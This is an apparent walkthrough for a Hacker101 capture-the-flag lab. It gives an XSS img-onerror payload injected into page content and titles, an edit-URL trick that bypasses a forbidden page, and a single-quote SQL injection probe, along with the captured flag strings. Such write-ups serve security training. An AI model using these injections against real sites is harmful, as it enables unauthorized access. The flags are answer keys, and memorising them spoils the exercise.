# Flag 1:

In the first page: `https://7d153c64de7f9b3f05a5036b8d16fab4.ctf.hacker101.com/page/1`

Just inject the simple JS payload: `<img src="" onerror="alert('XSS') alt="Uh oh...">`

Get the flag: `^FLAG^126a72e7113feb97a1acd604bbf4e4525d4e011c082f47c9d68ad646fde9f4bc$FLAG$`

# Flag 2:

In the first page: `https://7d153c64de7f9b3f05a5036b8d16fab4.ctf.hacker101.com/page/1`

Just inject the same payload in the title section: `<img src="" onerror="alert('XSS') alt="Uh oh...">`

Go back and then enter Page 1 again. A pop-up will appear with the flag:

`^FLAG^8bae5264f454cda1d4d904960e7bf9c2775fb3cf1e50901abdf33f55e94fb264$FLAG$`

# Flag 3:

If you go to Page 6, the webpage shows you a Forbidden message, which means something is there, but you don't have permission to access it. So, you can change the URL to:

`https://7d153c64de7f9b3f05a5036b8d16fab4.ctf.hacker101.com/page/edit/6`

Get the flag:

`^FLAG^76549c9e25a65fddbb71b52726998eea0ca5d30b40d361a14d61606004529073$FLAG$`

# Flag 4:

You can go to Page 6 and just add a single quote after 6, like this:

`https://7d153c64de7f9b3f05a5036b8d16fab4.ctf.hacker101.com/page/edit/6'`

Get the flag: `^FLAG^64a14b81a08118ef2bf51ffe10b4353da3ab1148d3d2b8a38a1d54f20a928d5a$FLAG$`

